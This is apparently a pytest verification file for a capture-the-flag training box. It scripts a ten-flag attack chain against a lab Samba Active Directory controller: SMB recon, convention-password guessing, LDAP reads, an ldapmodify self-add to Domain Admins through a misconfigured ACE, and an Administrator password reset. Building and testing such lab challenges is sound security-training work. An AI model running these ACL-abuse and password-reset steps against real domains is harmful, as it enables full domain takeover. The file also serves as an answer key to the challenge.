"""Phase 23 verification: domainzero-legendary-domainfall -- the
Legendary tier of "Domain Zero Directory", synthesizing the game's
whole arc into one final engagement against the real Samba AD DC.

Headline technique: real AD ACL abuse culminating in genuine domain
takeover -- NOT literal DCSync. A pre-build spike confirmed DCSync
(both Impacket's secretsdump.py -just-dc and Samba's own `samba-tool
drs` replication tooling) is not reliably achievable against this
Samba AD DC: Impacket's DRSUAPI/NDR client code was never tested
against non-Windows AD servers (confirmed via Impacket's own issue
tracker -- a maintainer-acknowledged, unfixed interop gap, different
and inconsistent errors across Samba versions, no credible fix), and
`samba-tool drs clone-dc-database`/`replicate` need much broader
join-level rights (schema + configuration NC access) than a narrowly-
granted domain-NC-only ACE provides. The real, empirically-verified
mechanic instead: a leftover ACE grants a low-privilege account both
WriteProperty on Domain Admins' own `member` attribute AND the
Self-Membership extended right -- confirmed by direct reproduction
that BOTH are required together (Self-Membership alone is rejected
with "insufficient access rights"). That combination lets the account
add itself to Domain Admins via a plain `ldapmodify`, after which a
genuine Domain Admin can reset the real Administrator account's own
password (a standard unicodePwd MODIFY_REPLACE, no old password
needed) and log in as Administrator directly -- real, complete domain
takeover, achieved entirely through mechanics already proven
elsewhere in this game (password-convention guessing, LDAP attribute
reads, ACL abuse), not a new, unverified one.

10 real flags, climbing difficulty: SMB recon revealing a weak-
password-convention foothold (flags 1-2) -> the foothold account's
own description, hinting at a leftover AD rights grant (flag 3) ->
Domain Admins' own description, a second technical hint (flag 4) ->
exploiting the real ACE to self-add into Domain Admins, proven via a
group-gated SMB share (flags 5-6) -> resetting the real Administrator
account's password with the new Domain Admin rights, proven via an
Administrator-gated SMB share (flags 7-10, the last being the final
root.txt-equivalent flag).

Real SMB, real authenticated LDAPS binds, a real ACL-abuse write, a
real password reset -- no mocks. Requires the box image already built
(ctf-boxes/domainzero-legendary-domainfall:latest), `smbclient` and
`ldap-utils` on PATH, and a running orchestrator reachable at
ORCHESTRATOR_TEST_URL.
"""
import base64
import hashlib
import hmac
import os
import secrets as pysecrets
import subprocess
import tempfile

import pytest
import requests

BASE_URL = os.environ.get("ORCHESTRATOR_TEST_URL", "http://127.0.0.1:9100")
BOX_ID = "domainzero-legendary-domainfall"
_TEAM_ID_BASE = pysecrets.randbelow(1_000_000)

MIGRATION_USER = "m.osei"
MIGRATION_PASSWORD = "MOsei-Welcome-2026!"  # fixed/narrative -- derivable from the staff-directory's own stated convention
DECOY_USER = "j.alvarez"
DECOY_PASSWORD = "NotTheWeakOne#2026"  # a real, correctly-authenticating account with no Domain Admins membership at all
NEW_ADMIN_PASSWORD = "DomainfallPwn-99!"  # chosen by the player (us, in this test) -- not a fixed credential the box ships with
BASE_DN = "DC=domainzero,DC=local"

# The real exploitable ACE's two GUIDs -- WriteProperty on 'member'
# plus the Self-Membership extended right. Both confirmed required
# together via a pre-build spike (Self-Membership alone was rejected
# with "insufficient access rights").
_MEMBER_ATTR_GUID = "bf9679c0-0de6-11d0-a285-00aa003049e2"
_SELF_MEMBERSHIP_GUID = "ab721a53-1e2f-11d0-9819-00aa0040529b"


def expected_flag(secret: str, n: int) -> str:
    digest = hmac.new(secret.encode(), f"{BOX_ID}:{n}".encode(), hashlib.sha256).hexdigest()
    return f"HLC{{{digest[:10]}}}"


def _port(inst: dict, container_port: int) -> int:
    for p in inst["ports"]:
        if p["container_port"] == container_port:
            return p["host_port"]
    raise AssertionError(f"no port {container_port} in instance ports: {inst['ports']}")


def _smb_get(host: str, port: int, share: str, filename: str, user: str | None = None, password: str | None = None) -> str:
    with tempfile.TemporaryDirectory() as tmp:
        local_path = os.path.join(tmp, "out")
        auth = ["-N"] if user is None else ["-U", f"DOMAINZERO\\{user}%{password}"]
        cmd = ["smbclient", f"//{host}/{share}", "-p", str(port), *auth, "-c", f"get {filename} {local_path}"]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
        assert result.returncode == 0, f"smbclient failed: {result.stdout} {result.stderr}"
        with open(local_path) as f:
            return f.read()


def _smb_access_denied(host: str, port: int, share: str, filename: str, user: str, password: str) -> bool:
    cmd = [
        "smbclient", f"//{host}/{share}", "-p", str(port),
        "-U", f"DOMAINZERO\\{user}%{password}", "-c", f"get {filename} /tmp/x",
    ]
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
    return "NT_STATUS_ACCESS_DENIED" in result.stdout or "NT_STATUS_ACCESS_DENIED" in result.stderr


def _ldap_description(host: str, port: int, bind_dn: str, bind_password: str, target_cn: str) -> str:
    result = subprocess.run(
        [
            "ldapsearch", "-x", "-H", f"ldaps://{host}:{port}",
            "-D", bind_dn, "-w", bind_password,
            "-b", BASE_DN, f"(cn={target_cn})", "description",
        ],
        capture_output=True, text=True, timeout=20,
        env={**os.environ, "LDAPTLS_REQCERT": "never"},
    )
    assert result.returncode == 0, f"ldapsearch failed: {result.stderr}"
    # LDIF line-folding (RFC 2849): a continuation line starts with a
    # single space and is logically part of the previous line -- this
    # box's own longer description values wrap across several lines,
    # so the raw attribute value has to be unfolded first.
    unfolded = []
    for line in result.stdout.splitlines():
        if line.startswith(" ") and unfolded:
            unfolded[-1] += line[1:]
        else:
            unfolded.append(line)
    for line in unfolded:
        if line.startswith("description:"):
            return line.split(":", 1)[1].strip()
    raise AssertionError(f"no description attribute in ldapsearch output: {result.stdout}")


def _ldapmodify(host: str, port: int, bind_dn: str, bind_password: str, ldif: str):
    with tempfile.NamedTemporaryFile(mode="w", suffix=".ldif", delete=False) as f:
        f.write(ldif)
        ldif_path = f.name
    try:
        result = subprocess.run(
            [
                "ldapmodify", "-x", "-H", f"ldaps://{host}:{port}",
                "-D", bind_dn, "-w", bind_password, "-f", ldif_path,
            ],
            capture_output=True, text=True, timeout=20,
            env={**os.environ, "LDAPTLS_REQCERT": "never"},
        )
        assert result.returncode == 0, f"ldapmodify failed: {result.stdout} {result.stderr}"
    finally:
        os.unlink(ldif_path)


def _self_add_to_domain_admins(host: str, port: int):
    """The real exploit: m.osei adds itself to Domain Admins, using
    the leftover WriteProperty(member)+Self-Membership ACE."""
    _ldapmodify(
        host, port, f"CN={MIGRATION_USER},CN=Users,{BASE_DN}", MIGRATION_PASSWORD,
        f"dn: CN=Domain Admins,CN=Users,{BASE_DN}\n"
        "changetype: modify\n"
        "add: member\n"
        f"member: CN={MIGRATION_USER},CN=Users,{BASE_DN}\n",
    )


def _reset_administrator_password(host: str, port: int, new_password: str):
    """The real payoff: m.osei, now a genuine Domain Admin, resets
    Administrator's own password -- a standard unicodePwd
    MODIFY_REPLACE, no old password needed."""
    pw_b64 = base64.b64encode(f'"{new_password}"'.encode("utf-16-le")).decode()
    _ldapmodify(
        host, port, f"CN={MIGRATION_USER},CN=Users,{BASE_DN}", MIGRATION_PASSWORD,
        f"dn: CN=Administrator,CN=Users,{BASE_DN}\n"
        "changetype: modify\n"
        "replace: unicodePwd\n"
        f"unicodePwd:: {pw_b64}\n",
    )


@pytest.fixture(params=["docker", "kubernetes"])
def box_instance(request):
    backend = request.param
    team_id = _TEAM_ID_BASE + (1 if backend == "docker" else 2)
    secret = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id, "box_id": BOX_ID, "team_secret": secret, "backend": backend},
    )
    r.raise_for_status()
    inst = r.json()
    try:
        yield inst, secret, backend
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")


def test_full_ten_flag_chain(box_instance):
    inst, secret, backend = box_instance
    host = inst["entry_host"]
    smb_port, ldaps_port = _port(inst, 445), _port(inst, 636)

    # Flags 1-2: guest SMB recon, ending in a password-convention hint.
    welcome = _smb_get(host, smb_port, "corp-share", "welcome.txt")
    assert expected_flag(secret, 1) in welcome
    staff = _smb_get(host, smb_port, "corp-share", "staff-directory.txt")
    assert expected_flag(secret, 2) in staff
    assert MIGRATION_USER in staff

    # Flag 3: the guessed convention password genuinely authenticates,
    # and m.osei's own description hints at the real headline bug.
    desc_migration = _ldap_description(
        host, ldaps_port, f"CN={MIGRATION_USER},CN=Users,{BASE_DN}", MIGRATION_PASSWORD, MIGRATION_USER
    )
    assert expected_flag(secret, 3) in desc_migration
    assert "Domain Admins" in desc_migration

    # Flag 4: Domain Admins' own description -- readable by any
    # authenticated bind under AD's own default ACLs, same as every
    # other AD box's own low-stakes attribute-read convention.
    desc_da = _ldap_description(
        host, ldaps_port, f"CN={MIGRATION_USER},CN=Users,{BASE_DN}", MIGRATION_PASSWORD, "Domain Admins"
    )
    assert expected_flag(secret, 4) in desc_da

    # The real exploit: self-add to Domain Admins via the leftover ACE.
    _self_add_to_domain_admins(host, ldaps_port)

    # Flags 5-6: a share gated by real Samba GROUP membership (not a
    # per-account ACL), proving the self-add genuinely took effect.
    boardroom_readme = _smb_get(
        host, smb_port, "boardroom-restricted", "readme.txt", user=MIGRATION_USER, password=MIGRATION_PASSWORD
    )
    assert expected_flag(secret, 5) in boardroom_readme
    next_steps = _smb_get(
        host, smb_port, "boardroom-restricted", "next-steps.txt", user=MIGRATION_USER, password=MIGRATION_PASSWORD
    )
    assert expected_flag(secret, 6) in next_steps

    # The gate actually gates -- a plain domain user (not in Domain
    # Admins, authenticating with their own real, correct password) can't
    # reach this share.
    assert _smb_access_denied(host, smb_port, "boardroom-restricted", "readme.txt", DECOY_USER, DECOY_PASSWORD)

    # The real payoff: reset Administrator's own password using the
    # new, genuine Domain Admin rights.
    _reset_administrator_password(host, ldaps_port, NEW_ADMIN_PASSWORD)

    # Flags 7-10: gated specifically to the Administrator account's
    # own identity, not to any fixed password this box shipped with --
    # proving the reset genuinely worked, not that some pre-set
    # credential happened to match.
    takeover = _smb_get(
        host, smb_port, "domain-root", "takeover-confirmed.txt", user="Administrator", password=NEW_ADMIN_PASSWORD
    )
    assert expected_flag(secret, 7) in takeover
    decommission = _smb_get(
        host, smb_port, "domain-root", "decommission-notes.txt", user="Administrator", password=NEW_ADMIN_PASSWORD
    )
    assert expected_flag(secret, 8) in decommission
    cleanup = _smb_get(
        host, smb_port, "domain-root", "cleanup-todo.txt", user="Administrator", password=NEW_ADMIN_PASSWORD
    )
    assert expected_flag(secret, 9) in cleanup
    root = _smb_get(
        host, smb_port, "domain-root", "root.txt", user="Administrator", password=NEW_ADMIN_PASSWORD
    )
    assert expected_flag(secret, 10) in root

    # The gate actually gates -- a Domain Admin who ISN'T Administrator
    # specifically still can't reach the Administrator-only share.
    assert _smb_access_denied(host, smb_port, "domain-root", "root.txt", MIGRATION_USER, MIGRATION_PASSWORD)


def test_idempotent_create(box_instance):
    inst, secret, backend = box_instance
    r = requests.post(
        f"{BASE_URL}/instances",
        json={
            "team_id": inst["team_id"], "box_id": BOX_ID, "team_secret": "a-different-secret-must-be-ignored",
            "backend": backend,
        },
    )
    r.raise_for_status()
    assert r.json()["instance_id"] == inst["instance_id"]


def test_cross_team_flag_isolation(box_instance):
    inst, secret, backend = box_instance
    team_id_b = inst["team_id"] + 1000
    secret_b = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id_b, "box_id": BOX_ID, "team_secret": secret_b, "backend": backend},
    )
    r.raise_for_status()
    inst_b = r.json()
    try:
        host_a, port_a = inst["entry_host"], _port(inst, 445)
        host_b, port_b = inst_b["entry_host"], _port(inst_b, 445)
        welcome_a = _smb_get(host_a, port_a, "corp-share", "welcome.txt")
        welcome_b = _smb_get(host_b, port_b, "corp-share", "welcome.txt")
        assert expected_flag(secret, 1) in welcome_a
        assert expected_flag(secret_b, 1) in welcome_b
        assert expected_flag(secret, 1) != expected_flag(secret_b, 1)
        assert expected_flag(secret, 1) not in welcome_b
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst_b['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")
